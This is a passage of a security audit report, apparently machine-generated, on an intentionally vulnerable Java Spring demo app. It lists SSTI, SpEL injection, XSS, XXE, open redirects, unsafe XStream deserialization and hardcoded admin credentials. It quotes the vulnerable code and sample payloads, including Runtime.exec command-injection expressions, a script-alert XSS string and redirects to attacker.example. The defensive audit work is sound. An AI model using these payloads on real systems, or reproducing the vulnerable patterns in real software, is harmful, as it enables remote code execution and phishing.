- **Explanation**: The check `checkSSRFWithoutRedirect(url)` only validates the *initial* URL (no redirect evaluation, so a redirect from an allowed host to a private/internal host bypasses the guard), and the actual fetch (`HttpUtil.get(url)`) follows redirects without the SSRF hook. Setting `networkaddress.cache.negative.ttl` to `0` also mutates JVM-wide networking state, weakening DNS-cache protections for the whole process. This is a DNS-rebind-oriented SSRF primitive with the redirect-safety check defeated.

## src/main/java/org/joychou/controller/SSTI.java

### [CRITICAL] Server-Side Template Injection in Velocity endpoint

- **File**: `src/main/java/org/joychou/controller/SSTI.java:37`
- **CWE**: CWE-94 (Improper Control of Generation of Code)
- **Evidence**:
```
@GetMapping("/velocity")
public void velocity(String template) {
    Velocity.init();
    VelocityContext context = new VelocityContext();
    context.put("author", "Elliot A.");
    ...
    StringWriter swOut = new StringWriter();
    Velocity.evaluate(context, swOut, "test", template);
}
```
- **Explanation**: The `template` parameter is bound directly from the HTTP request and passed verbatim as the Velocity template to `Velocity.evaluate(...)` with no validation, sanitization, or encoding. Velocity's template evaluator evaluates arbitrary expressions, so an attacker can supply a template that leverages Java reflection to obtain a `Runtime` instance and execute arbitrary system commands (e.g., the payload documented in the method's own comment, using `forName("java.lang.Runtime")...getMethod("getRuntime",null).invoke(null,null).exec(...)`). This results in unauthenticated remote code execution on the host running the application — arbitrary command execution, data access, or further system compromise. The technique is not fixed by Velocity versions generally; the fix is to avoid rendering user-supplied templates and to use a safe templating approach (or pass untrusted data as context variables, never as the template source).

_No other vulnerabilities found in this file._

## src/main/java/org/joychou/controller/SpEL.java

### [CRITICAL] SpEL injection leading to remote code execution via `/spel/vuln1`
- **File**: `src/main/java/org/joychou/controller/SpEL.java:27`
- **CWE**: CWE-94
- **Evidence**:
```
@RequestMapping("/spel/vuln1")
public String spel_vuln1(String value) {
    ExpressionParser parser = new SpelExpressionParser();
    return parser.parseExpression(value).getValue().toString();
}
```
- **Explanation**: The raw HTTP request parameter `value` is passed straight into `SpelExpressionParser.parseExpression(...)` and the resulting expression is evaluated without any sandboxing. An attacker can supply a full SpEL expression such as `T(java.lang.Runtime).getRuntime().exec('open -a Calculator')` or `Runtime.getRuntime().exec(new String[]{'/bin/sh','-c','...'})` to execute arbitrary commands in the application process with the privileges of the Spring service. Also note that `getValue().toString()` will throw on non-string results, and there is no output escaping. This is remote code execution.

### [CRITICAL] SpEL injection leading to remote code execution via `/spel/vuln2`
- **File**: `src/main/java/org/joychou/controller/SpEL.java:40`
- **CWE**: CWE-94
- **Evidence**:
```
StandardEvaluationContext context = new StandardEvaluationContext();
SpelExpressionParser parser = new SpelExpressionParser();
Expression expression = parser.parseExpression(value, new TemplateParserContext());
Object x = expression.getValue(context);    // trigger vulnerability point
return x.toString();   // response
```
- **Explanation**: Here the attacker-controlled `value` is parsed with a full-featured `StandardEvaluationContext` (which permits type access via `T(...)`, bean references, method calls and static-method invocation) and evaluated directly. With a malicious payload such as `#{T(java.lang.Runtime).getRuntime().exec('id')}` or `T(java.lang.Runtime).getRuntime().exec(...)`, the attacker executes arbitrary commands on the server and can also exfiltrate the application's environment via the returned object. This is unauthenticated remote code execution plus disclosure of internal state. (Note: the `spel/sec` endpoint using `SimpleEvaluationContext.forReadOnlyDataBinding()` is a mitigation pattern, not the exploitable path; the two `vuln` endpoints are the vulnerable ones.)

## src/main/java/org/joychou/controller/URLRedirect.java

### [MEDIUM] Open Redirect via Spring `redirect:` view in `/redirect`
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:33`
- **CWE**: CWE-601
- **Evidence**:
```
    @GetMapping("/redirect")
    public String redirect(@RequestParam("url") String url) {
        return "redirect:" + url;
    }
```
- **Explanation**: The attacker-controlled `url` parameter is concatenated directly into the redirect view without any validation or allowlist. A request such as `GET /urlRedirect/redirect?url=https://attacker.example/phish` causes the server to issue a 302 to an external attacker-controlled site (including scheme-relative values like `//evil.com`). This enables phishing/credential-harvesting pages and abuse of the trusted application origin, contrary to the "security code" design intent.

### [MEDIUM] Open Redirect via manual `Location` header in `/setHeader`
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:45`
- **CWE**: CWE-601
- **Evidence**:
```
    public static void setHeader(HttpServletRequest request, HttpServletResponse response) {
        String url = request.getParameter("url");
        response.setStatus(HttpServletResponse.SC_MOVED_PERMANENTLY); // 301 redirect
        response.setHeader("Location", url);
    }
```
- **Explanation**: The `url` parameter is copied verbatim into the `Location` header with no validation, so any external URL is honored and returned as a 301. Because it is a Permanent redirect, browsers may cache the attacker-controlled destination. An attacker can direct users off-site using the application's trusted hostname for phishing/malicious navigation.

### [MEDIUM] Open Redirect via `sendRedirect` in `/sendRedirect`
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:56`
- **CWE**: CWE-601
- **Evidence**:
```
    public static void sendRedirect(HttpServletRequest request, HttpServletResponse response) throws IOException {
        String url = request.getParameter("url");
        response.sendRedirect(url); // 302 redirect
    }
```
- **Explanation**: No validation is applied to `url` before passing it to `sendRedirect`, which will emit a redirect to any attacker-supplied URL (absolute or malformed scheme-relative values). The endpoint is documented as safe but performs an unconstrained external redirect, enabling phishing and misdirected links that appear to come from this application.

### [LOW] Open forward to arbitrary internal paths in `/forward`
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:68`
- **CWE**: CWE-284
- **Evidence**:
```
    public static void forward(HttpServletRequest request, HttpServletResponse response) {
        String url = request.getParameter("url");
        RequestDispatcher rd = request.getRequestDispatcher(url);
        try {
            rd.forward(request, response);
        } catch (Exception e) {
            e.printStackTrace();
        }
    }
```
- **Explanation**: The `url` parameter is passed directly to `getRequestDispatcher()`, so an attacker can forward the request to any internal path within the application (e.g. `/urlRedirect/forward?url=/someInternalResource` or paths outside the intended `/urlRedirect` scope). This lets a caller reach internal dispatch targets without being confined to the intended public flow, bypassing the structural access restrictions the endpoint was designed around (and the comment claiming it is "safe"). It also swallows exceptions and leaks stack traces to the caller via `printStackTrace()`.

## src/main/java/org/joychou/controller/XSS.java

### [HIGH] Reflected XSS in `/xss/reflect` endpoint
- **File**: `src/main/java/org/joychou/controller/XSS.java:29`
- **CWE**: CWE-79
- **Evidence**:
```java
    @RequestMapping("/reflect")
    @ResponseBody
    public static String reflect(String xss) {
        return xss;
    }
```
- **Explanation**: The user-supplied `xss` parameter is returned verbatim in the response body with no output encoding. Spring writes a String `@ResponseBody` as the response content (rendered as HTML by the browser), so a request such as `GET /xss/reflect?xss=<script>alert(1)</script>` executes the payload in the origin of the vulnerable application. The attacker can craft a link to this endpoint; when a victim clicks it, attacker-controlled script runs in the victim's browser, capable of reading session-bearing pages, making authenticated requests, or data exfiltration.

### [CRITICAL] Stored XSS via cookie persistence and unencoded reflection in `/xss/stored/show`
- **File**: `src/main/java/org/joychou/controller/XSS.java:40`
- **CWE**: CWE-79
- **Evidence**:
```java
    @RequestMapping("/stored/store")
    @ResponseBody
    public String store(String xss, HttpServletResponse response) {
        Cookie cookie = new Cookie("xss", xss);
        response.addCookie(cookie);
        return "Set param into cookie";
    }
```
and the read-back endpoint:
```java
    @RequestMapping("/stored/show")
    @ResponseBody
    public String show(@CookieValue("xss") String xss) {
        return xss;
    }
```
- **Explanation**: `/xss/stored/store` writes the raw, unvalidated query parameter into a cookie named `xss`. Any visitor who opens `/xss/stored/store?xss=<script>alert(1)</script>` (or lets an attacker craft that link) causes the payload to persist in the cookie. When that same browser then visits `/xss/stored/show`, the cookie value is echoed back verbatim as the response body with no encoding, so the stored payload executes in the application's origin on every request to that endpoint — persistent stored XSS across sessions, not just one-time reflection. (The cookie is also issued without `HttpOnly`/`Secure`, leaving it readable from JavaScript and sent over plain HTTP, though that is secondary to the injection.)

## src/main/java/org/joychou/controller/XStreamRce.java

### [CRITICAL] Unsafe XStream deserialization of attacker-controlled XML

- **File**: `src/main/java/org/joychou/controller/XStreamRce.java:28`
- **CWE**: CWE-502
- **Evidence**:
```
        XStream xstream = new XStream(new DomDriver());
        xstream.addPermission(AnyTypePermission.ANY); // This will cause all XStream versions to be affected.
        xstream.fromXML(xml);
```
- **Explanation**: The endpoint reads an untrusted request body and deserializes it with XStream while explicitly granting `AnyTypePermission.ANY`. This removes XStream’s type restrictions, allowing crafted XML to instantiate arbitrary classes and trigger gadget chains, potentially leading to remote code execution / arbitrary object instantiation. The endpoint does not enforce a restricted DTO set, disable unsafe unmarshalling, or provide authentication/authorization/input validation. An attacker can POST malicious XML to `/xstream` and execute attacker-controlled logic or access sensitive application state, depending on available gadgets/dependencies.

## src/main/java/org/joychou/controller/XXE.java

### [HIGH] XXE via `XMLReader/vuln` endpoint — unrestricted XML parsing
- **File**: `src/main/java/org/joychou/controller/XXE.java:53`
- **CWE**: CWE-611
- **Evidence**:
```
XMLReader xmlReader = XMLReaderFactory.createXMLReader();
xmlReader.parse(new InputSource(new StringReader(body)));  // parse xml
```
- **Explanation**: Raw POST body is parsed by an XMLReader with no feature restrictions. An attacker can supply a DTD with external entities to read local files or trigger outbound requests.

### [HIGH] XXE via `/SAXBuilder/vuln` endpoint — unrestricted jdom2 SAXBuilder
- **File**: `src/main/java/org/joychou/controller/XXE.java:92`
- **CWE**: CWE-611
- **Evidence**:
```
SAXBuilder builder = new SAXBuilder();
// org.jdom2.Document document
builder.build(new InputSource(new StringReader(body)));  // cause xxe
```
- **Explanation**: jdom2 SAXBuilder default settings allow external general/parameter entities; attacker-controlled XML can expand external entities for file disclosure / SSRF.

### [HIGH] XXE via `/SAXReader/vuln` endpoint — unrestricted dom4j SAXReader
- **File**: `src/main/java/org/joychou/controller/XXE.java:129`
- **CWE**: CWE-611
- **Evidence**:
```
SAXReader reader = new SAXReader();
// org.dom4j.Document document
reader.read(new InputSource(new StringReader(body))); // cause xxe
```
- **Explanation**: dom4j SAXReader without `disallow-doctype-decl`/entity restrictions parses attacker XML; external entities are honored, enabling local file read or SSRF.

### [HIGH] XXE via `/SAXParser/vuln` endpoint — unrestricted SAXParserFactory
- **File**: `src/main/java/org/joychou/controller/XXE.java:166`
- **CWE**: CWE-611
- **Evidence**:
```
SAXParserFactory spf = SAXParserFactory.newInstance();
SAXParser parser = spf.newSAXParser();
parser.parse(new InputSource(new StringReader(body)), new DefaultHandler());  // parse xml
```
- **Explanation**: Default SAXParserFactory settings enable external entities; attacker XML is parsed directly, allowing file disclosure and SSRF.

### [HIGH] XXE via `/Digester/vuln` endpoint — unrestricted Digester
- **File**: `src/main/java/org/joychou/controller/XXE.java:204`
- **CWE**: CWE-611
- **Evidence**:
```
Digester digester = new Digester();
digester.parse(new StringReader(body));  // parse xml
```
- **Explanation**: Digester with default settings allows external entities; attacker-controlled XML is parsed, permitting file read / SSRF.

### [HIGH] XXE via `/DocumentBuilder/vuln` endpoint — unrestricted DocumentBuilderFactory
- **File**: `src/main/java/org/joychou/controller/XXE.java:239`
- **CWE**: CWE-611
- **Evidence**:
```
DocumentBuilderFactory dbf = DocumentBuilderFactory.newInstance();
DocumentBuilder db = dbf.newDocumentBuilder();
InputSource is = new InputSource(request.getInputStream());
Document document = db.parse(is);  // parse xml
```
- **Explanation**: Default factory (external entities enabled) parses raw request stream. Worse, the parsed document content is reflected back in the response, making exfiltrated file contents directly readable by the attacker.

### [HIGH] XXE via `/DocumentBuilder/xinclude/vuln` endpoint — XInclude-enabled unrestricted parser
- **File**: `src/main/java/org/joychou/controller/XXE.java:292`
- **CWE**: CWE-611
- **Evidence**:
```
DocumentBuilderFactory dbf = DocumentBuilderFactory.newInstance();
dbf.setXIncludeAware(true);   // 支持XInclude
dbf.setNamespaceAware(true);  // 支持XInclude
DocumentBuilder db = dbf.newDocumentBuilder();
StringReader sr = new StringReader(body);
InputSource is = new InputSource(sr);
Document document = db.parse(is);  // parse xml
```
- **Explanation**: XInclude is enabled with no DTD/entity restrictions; attacker XML can pull in external resources, and parsing results are processed further. Enables file disclosure/SSRF.

### [HIGH] XXE via `/XMLReader/vuln` endpoint — unrestricted SAXParserFactory-derived XMLReader
- **File**: `src/main/java/org/joychou/controller/XXE.java:348`
- **CWE**: CWE-611
- **Evidence**:
```
SAXParserFactory spf = SAXParserFactory.newInstance();
SAXParser saxParser = spf.newSAXParser();
XMLReader xmlReader = saxParser.getXMLReader();
xmlReader.parse(new InputSource(new StringReader(body)));
```
- **Explanation**: No feature restrictions are set on the factory/reader; attacker XML is parsed with external entities honored. Enables file disclosure / SSRF.

### [HIGH] XXE via `/DocumentHelper/vuln` endpoint — unrestricted dom4j DocumentHelper
- **File**: `src/main/java/org/joychou/controller/XXE.java:392`
- **CWE**: CWE-611
- **Evidence**:
```
DocumentHelper.parseText(body); // parse xml
```
- **Explanation**: dom4j's DocumentHelper.parseText with default settings parses attacker-controlled XML with external entities enabled, allowing local file read / SSRF.

### [HIGH] XXE via `/xmlbeam/vuln` endpoint — ProjectedPayload XPath XML binding (CVE-2018-1259)
- **File**: `src/main/java/org/joychou/controller/XXE.java:419`
- **CWE**: CWE-611
- **Evidence**:
```
@PostMapping(value = "/xmlbeam/vuln")
HttpEntity<String> post(@RequestBody UserPayload user) {
    ...
}
...
@ProjectedPayload
public interface UserPayload {
    @XBRead("//userName")
    String getUserName();
}
```
- **Explanation**: The `@ProjectedPayload` XML binding (Spring Data Web / xmlbeam) parses attacker-controlled XML with XPath extraction without disallowing DTDs/external entities (the CVE-2018-1259 condition). An attacker can supply XML with an external entity to read files or trigger server-side requests.

Note: the `/sec` and `/Sec` variants (e.g., lines 63-83, 102-121, 141-158, 178-195, 213-230, 263-283, 312-339, 362-381) correctly disable the doctype and entity features and are not vulnerabilities.

## src/main/java/org/joychou/controller/othervulns/ooxmlXXE.java

### [HIGH] XML External Entity (XXE) injection via unsafe XSSFWorkbook parsing of untrusted upload
- **File**: `src/main/java/org/joychou/controller/othervulns/ooxmlXXE.java:46`
- **CWE**: CWE-611 (Improper Restriction of XML External Entity Reference)
- **Evidence**:
```java
XSSFWorkbook wb = new XSSFWorkbook(file.getInputStream()); // xxe vuln
```
- **Explanation**: The endpoint accepts an attacker-controlled `MultipartFile` and hands its stream directly to `new XSSFWorkbook(...)` without disabling external entities, DTDs, or any XML parser hardening (e.g., no `XMLInputFactory`/`SAXParserFactory` with `disableDefaultEntityResolution`, no POI security configuration). Files with XML-based OOXML content (e.g., `Content_Types.xml`, sheet XML) are parsed by the XML parser underneath POI. On POI versions in the affected range (<= 3.10, per the file's own comment; DoS also present <= 3.14), a crafted `.xlsx` can carry a DTD with external entities causing the parser to resolve/expand external resources — leading to local file disclosure and denial of service, and potentially SSRF depending on parser behavior and environment. Exploiting it requires only an authenticated request to the (unauthenticated) upload endpoint, so any remote user can trigger it. Fix: upgrade to POI >= 3.15 (and configure the parser to disallow external entities / DTDs), and validate/sanitize uploads.

Note: the endpoint also performs no file-type or size validation before parsing, which compounds the risk (uncontrolled parser input / resource exhaustion), but this is secondary to the XXE defect itself and is not listed as a separate finding.

## src/main/java/org/joychou/controller/othervulns/xlsxStreamerXXE.java

### [HIGH] XML External Entity (XXE) injection via untrusted xlsx upload

- **File**: `src/main/java/org/joychou/controller/othervulns/xlsxStreamerXXE.java:36`
- **CWE**: CWE-611 (Improper Restriction of XML External Entity Reference)
- **Evidence**:
```java
@PostMapping("/readxlsx")
public void xllx_streamer_xxe(MultipartFile file) throws IOException {
    StreamingReader.builder().open(file.getInputStream());
}
```
- **Explanation**: The controller passes the attacker-controlled multipart file directly to `StreamingReader`, which parses the xlsx (a ZIP of XML, e.g. `xl/workbook.xml`) without disabling external entity processing. A malicious `.xlsx` containing a DTD with an external entity reference (e.g., `SYSTEM "file:///..."` or an attacker-controlled URL) can be used to exfiltrate local files, reach internal/network resources via the XML parser, or trigger entity-expansion resource exhaustion against the server. The same unsafe call is reused in `main` (line 41). The header comment itself notes the intended impact and the fix (upgrade `xlsx-streamer` to >= 2.1.0). The endpoint also does not validate, size-limit, or sanitize the uploaded file, so any unauthenticated attacker who can reach `/readxlsx` can trigger the parser on arbitrary content.

Note: this file appears to be an intentionally vulnerable demonstration asset (per its name/comment); the review reports it because it is present in the source tree. If this is a training/vulnerable-app repository, it should not be deployed to any non-isolated environment. There is no other exploitable flaw in the file (e.g., no hardcoded credentials; the `main` method only reads a local `poc.xlsx`).

## src/main/java/org/joychou/security/WebSecurityConfig.java

### [HIGH] Hardcoded plaintext credentials for in-memory users, with no password encoder
- **File**: `src/main/java/org/joychou/security/WebSecurityConfig.java:113`
- **CWE**: CWE-798 (Use of Hard-coded Credentials) / CWE-256 (Plaintext Storage of a Password)
- **Evidence**:
```java
auth
        .inMemoryAuthentication()
        .withUser("joychou").password("joychou123").roles("USER").and()
        .withUser("admin").password("admin123").roles("USER", "ADMIN");
```
- **Explanation**: Privileged credentials (`admin`/`admin123`, with ADMIN role) are committed in cleartext to the source tree. Anyone with read access to the repository — or who can obtain a source artifact — can authenticate to the running application as admin, bypassing any production authentication. In addition, no `PasswordEncoder` is configured anywhere in the security chain, so the in-memory users are stored/validated against plaintext passwords (Spring Security's default in-memory behavior), meaning the credential material is never protected at rest and can be leaked via logs, debugging dumps, or memory inspection. These should be removed from source and replaced with externally provisioned credentials using a strong encoder (e.g., BCrypt).

### [MEDIUM] CSRF protection is disabled by default and only enforced for the configured methods
- **File**: `src/main/java/org/joychou/security/WebSecurityConfig.java:31`
- **CWE**: CWE-352 (Cross-Site Request Forgery)
- **Evidence**:
```java
@Value("${joychou.security.csrf.enabled}")
private Boolean csrfEnabled = false;
...
private RequestMatcher csrfRequestMatcher = new RequestMatcher() {
    @Override
    public boolean matches(HttpServletRequest request) {
        HashSet<String> allowedMethods = new HashSet<>(Arrays.asList(csrfMethod));
        // return false表示不校验csrf
        if (!csrfEnabled) {
            return false;
        }
        return allowedMethods.contains(request.getMethod());
    }
};
...
http.csrf()
        .requireCsrfProtectionMatcher(csrfRequestMatcher)
        .ignoringAntMatchers(csrfExcludeUrl)
        .csrfTokenRepository(new CookieCsrfTokenRepository());
```
- **Explanation**: The CSRF filter is only active when the external property `joychou.security.csrf.enabled` is true — the code's own default is `false` (and the matcher explicitly returns false, disabling the protection entirely) whenever that flag is off. Additionally, the matcher only enforces CSRF for the configured methods (`csrfMethod`, defaulting to just `{"POST"}`), so GET/PUT/DELETE/PATCH requests to state-changing endpoints are never token-validated, and any URLs listed in `csrf.exclude.url` are excluded from protection as well. As deployed, any authenticated POST (or other verb) backed by browser cookies (JSESSIONID) can be triggered cross-site — a classic CSRF vector — so state-changing actions are forgable by a malicious site, and the weak-by-default posture makes CSRF protection easy to accidentally disable.

## src/main/resources/logback-online.xml

### [LOW] JMX configurator exposes Logback MBeans without authentication or network restrictions
- **File**: `src/main/resources/logback-online.xml:11`
- **CWE**: CWE-284 (Improper Access Control)
- **Evidence**:
```
    <jmxConfigurator/>
```
- **Explanation**: `<jmxConfigurator/>` registers Logback's MBeans (logger levels, appenders, logger contexts) in the JMX MBeanServer with no authentication, authorization, or restricted interface specified. If the application enables a remote JMX/RMI connector (e.g., `-Dcom.sun.management.jmxremote`) or the JMX service URL is reachable, an attacker can reconfigure logging — e.g., change logger levels, modify/replace appenders, alter root configuration, or redirect output — and read internal logger state. Negative consequence: operational/monitoring integrity loss and potential exposure of internal log data. Recommend removing the `<jmxConfigurator/>` (or disabling JMX entirely) in production and securing JMX with authentication and a restricted interface if it must be kept.

### [LOW] Untrusted log messages are written raw to the console, enabling ANSI/Jansi escape-sequence injection
- **File**: `src/main/resources/logback-online.xml:5`
- **CWE**: CWE-117 (Improper Output Neutralization for Logs / Terminal Escape Injection)
- **Evidence**:
```
            <pattern>[%thread] %highlight(%-5level) %cyan(%logger{15}) - %msg %n</pattern>
```
- **Explanation**: The `%msg` token emits the log message unmodified to the console. Combined with `<withJansi>true</withJansi>`, the output is used by ANSI/console-rendering tooling, so attacker-controlled bytes in a logged message (e.g., user-supplied input, request parameters, identifiers) are written verbatim — embedded ANSI escape sequences, control characters, or terminal manipulation codes reach the operator's terminal. Impact is limited to terminal spoofing/disruption (screen clearing, color spoofing, fake log lines) rather than code execution, but it can mislead operators and inflate/corrupt logs. Mitigation: avoid logging untrusted raw strings, sanitize/encode control characters in logged messages, or drop Jansi in favor of plain text output.

Also note (not reported as a finding): truncating logger names via `%logger{15}` and `<root level="info">` are cosmetic/operational choices, not security defects.
